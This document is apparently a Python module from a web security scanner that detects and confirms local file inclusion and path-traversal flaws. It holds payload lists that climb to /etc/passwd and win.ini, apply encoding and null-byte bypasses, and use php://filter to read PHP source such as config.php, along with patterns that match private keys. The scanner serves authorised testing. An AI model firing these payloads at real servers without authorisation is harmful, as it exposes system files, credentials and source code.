"""Technique-aware Local File Inclusion / path-traversal detection.

The LFI sibling of :mod:`core.detection.sqli_context` /
:mod:`core.detection.ssti_context`. Instead of flagging on a reflected path, a
loose token (``<?php``, ``DocumentRoot``, ``Warning...include``) or a server
error, it proves the SERVER returned real file content:

    file-read   -- a traversal / absolute-path payload makes a distinctive file
                   signature appear: /etc/passwd line shape, win.ini / boot.ini
                   sections, /proc/version Linux banner, an SSH private key. The
                   payload carries the PATH, never those bytes, so their
                   appearance (reflection-stripped, baseline-new) proves a read.

    php-filter  -- ``php://filter/convert.base64-encode/resource=..`` returns the
                   source file base64-encoded; decoding a NEW base64 blob yields
                   PHP source (``<?php`` / ``<?=``). A base64 blob that decodes
                   to source cannot be faked by reflection.

Depth is handled by a single root-climbing payload (``../`` * 12) rather than
iterating depths, so the probe count stays bounded. Pure helpers are offline
testable; the driver orchestrates them over an ``inject(value)`` boundary,
exactly like probe_and_confirm_sqli / probe_and_confirm_ssti.
"""

from __future__ import annotations

import base64
import re
from dataclasses import dataclass
from enum import Enum
from typing import Callable, List, Optional, Tuple

try:  # reuse the canonical reflection stripper; fall back if unavailable
    from vulnerability_verifier import _strip_reflection
except ImportError:  # pragma: no cover - exercised via crawler import paths
    try:
        from core.vulnerability_verifier import _strip_reflection
    except ImportError:
        def _strip_reflection(response_text: str, payload: str) -> str:
            if not response_text or not payload:
                return response_text or ""
            import html as _html
            import urllib.parse as _url
            out = response_text
            for variant in {payload, _html.escape(payload), _url.quote(payload)}:
                if variant:
                    out = re.sub(re.escape(variant), ' ', out, flags=re.IGNORECASE)
            return out


class LFITechnique(str, Enum):
    FILE_READ = "file-read"
    PHP_FILTER = "php-filter"


# Distinctive file-content signatures. None is a substring of the path payloads,
# so matching them on the stripped, baseline-diffed body is sound. (Kept in step
# with the hardened legacy LFI branch / LFIVerifier.)
_FILE_SIGNATURES: List[Tuple[str, str]] = [
    (r'root:[^:\n]*:0:0:[^:\n]*:/', '/etc/passwd'),
    (r'daemon:[^:\n]*:1:1:', '/etc/passwd'),
    (r'\[boot\s*loader\]', 'boot.ini'),
    (r'multi\(0\)disk\(0\)', 'boot.ini'),
    (r'\[fonts\]', 'win.ini'),
    (r'\[extensions\]', 'win.ini'),
    (r'-----BEGIN (?:RSA|DSA|EC|OPENSSH) PRIVATE KEY-----', 'private key'),
    (r'Linux version \d+\.\d+', '/proc/version'),
]

# One root-climbing payload covers any directory depth; the variants add the
# ../-filter bypass, URL/double-URL/overlong-UTF-8 encodings, the leading-slash
# absolute form, and the legacy PHP null-byte terminator.
_UNIX_PAYLOADS = [
    "/etc/passwd",
    "../../../../../../../../../../etc/passwd",
    "....//....//....//....//....//....//etc/passwd",
    "..%2f..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
    "%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "..%252f..%252f..%252f..%252f..%252fetc%252fpasswd",
    "..%c0%af..%c0%af..%c0%af..%c0%af..%c0%afetc%c0%afpasswd",
    "../../../../../../../../etc/passwd%00",
    "/proc/version",
]
_WINDOWS_PAYLOADS = [
    "..\\..\\..\\..\\..\\..\\..\\windows\\win.ini",
    "/../../../../../../windows/win.ini",
    "..%5c..%5c..%5c..%5c..%5cwindows%5cwin.ini",
]

# PHP wrapper source-disclosure resources (relative to the including script).
_PHP_FILTER_RESOURCES = ["index.php", "index", "config.php", "../index.php",
                         "../config.php", "/etc/passwd"]
_PHP_SOURCE_RE = re.compile(r'<\?php|\<\?=', re.I)
_B64_TOKEN_RE = re.compile(r'[A-Za-z0-9+/]{40,}={0,2}')


@dataclass(frozen=True)
class LFIFinding:
    technique: LFITechnique
    payload: str
    confidence: int
    evidence: str
    target_file: str = ""


# --------------------------------------------------------------------------- #
# File-content read (traversal / absolute path)
# --------------------------------------------------------------------------- #

def unix_payloads() -> List[str]:
    return list(_UNIX_PAYLOADS)


def windows_payloads() -> List[str]:
    return list(_WINDOWS_PAYLOADS)


def confirm_file_read(payload: str, response_text: str,
                      baseline_text: Optional[str] = None) -> Tuple[Optional[str], str]:
    """Return (file, evidence) if a distinctive file signature is present that is
    NEW vs baseline and not a reflection of the payload, else (None, "")."""
    if not response_text:
        return None, ""
    stripped = _strip_reflection(response_text, payload)
    for pattern, fname in _FILE_SIGNATURES:
        if re.search(pattern, stripped, re.I | re.M):
            if baseline_text and re.search(pattern, baseline_text, re.I | re.M):
                continue
            return fname, f"file content disclosed ({fname}): {pattern}"
    return None, ""


# --------------------------------------------------------------------------- #
# php://filter source disclosure
# --------------------------------------------------------------------------- #

def php_filter_payloads() -> List[str]:
    return [f"php://filter/convert.base64-encode/resource={r}" for r in _PHP_FILTER_RESOURCES]


def confirm_php_filter(payload: str, response_text: str,
                       baseline_text: Optional[str] = None) -> Tuple[bool, str]:
    """A NEW base64 blob in the response decodes to PHP source (<?php / <?=).

    Reflection-stripped and baseline-gated: a blob already present on the benign
    page is ignored, and the decoded-source check is specific enough that a
    stray base64 image/token cannot confirm.
    """
    if not response_text:
        return False, ""
    stripped = _strip_reflection(response_text, payload)
    baseline_tokens = set(_B64_TOKEN_RE.findall(baseline_text or ""))
    for token in _B64_TOKEN_RE.findall(stripped):
        if token in baseline_tokens:
            continue
        try:
            decoded = base64.b64decode(token + "=" * (-len(token) % 4), validate=False)
        except Exception:
            continue
        text = decoded.decode("latin-1", errors="replace")
        if _PHP_SOURCE_RE.search(text):
            return True, "php://filter disclosed PHP source (base64 decoded to <?php)"
    return False, ""


# --------------------------------------------------------------------------- #
# Driver: probe -> try wrappers/traversal -> confirm real read
# --------------------------------------------------------------------------- #

def probe_and_confirm_lfi(
    inject: Callable[[str], Optional[str]],
    *,
    original_value: str = "",
    baseline_text: Optional[str] = None,
) -> Optional[LFIFinding]:
    """Run the technique-typing LFI process against an ``inject`` boundary.

    ``inject(value)`` sends ``value`` as the parameter and returns the response
    body (or None). Tries php://filter source disclosure, then unix file reads,
    then windows file reads; returns the FIRST confirmed :class:`LFIFinding`,
    else None. LFI payloads REPLACE the value (the parameter is a path/filename).
    """
    if baseline_text is None:
        baseline_text = inject(original_value or "index")

    # 1) php://filter source disclosure (no filesystem traversal needed) -------
    for payload in php_filter_payloads():
        resp = inject(payload)
        if not resp:
            continue
        ok, evidence = confirm_php_filter(payload, resp, baseline_text)
        if ok:
            return LFIFinding(LFITechnique.PHP_FILTER, payload, 95, evidence, "php-source")

    # 2) unix file reads (root-climb + encodings + null byte) ------------------
    for payload in unix_payloads():
        resp = inject(payload)
        if not resp:
            continue
        fname, evidence = confirm_file_read(payload, resp, baseline_text)
        if fname:
            return LFIFinding(LFITechnique.FILE_READ, payload, 95, evidence, fname)

    # 3) windows file reads ----------------------------------------------------
    for payload in windows_payloads():
        resp = inject(payload)
        if not resp:
            continue
        fname, evidence = confirm_file_read(payload, resp, baseline_text)
        if fname:
            return LFIFinding(LFITechnique.FILE_READ, payload, 95, evidence, fname)

    return None
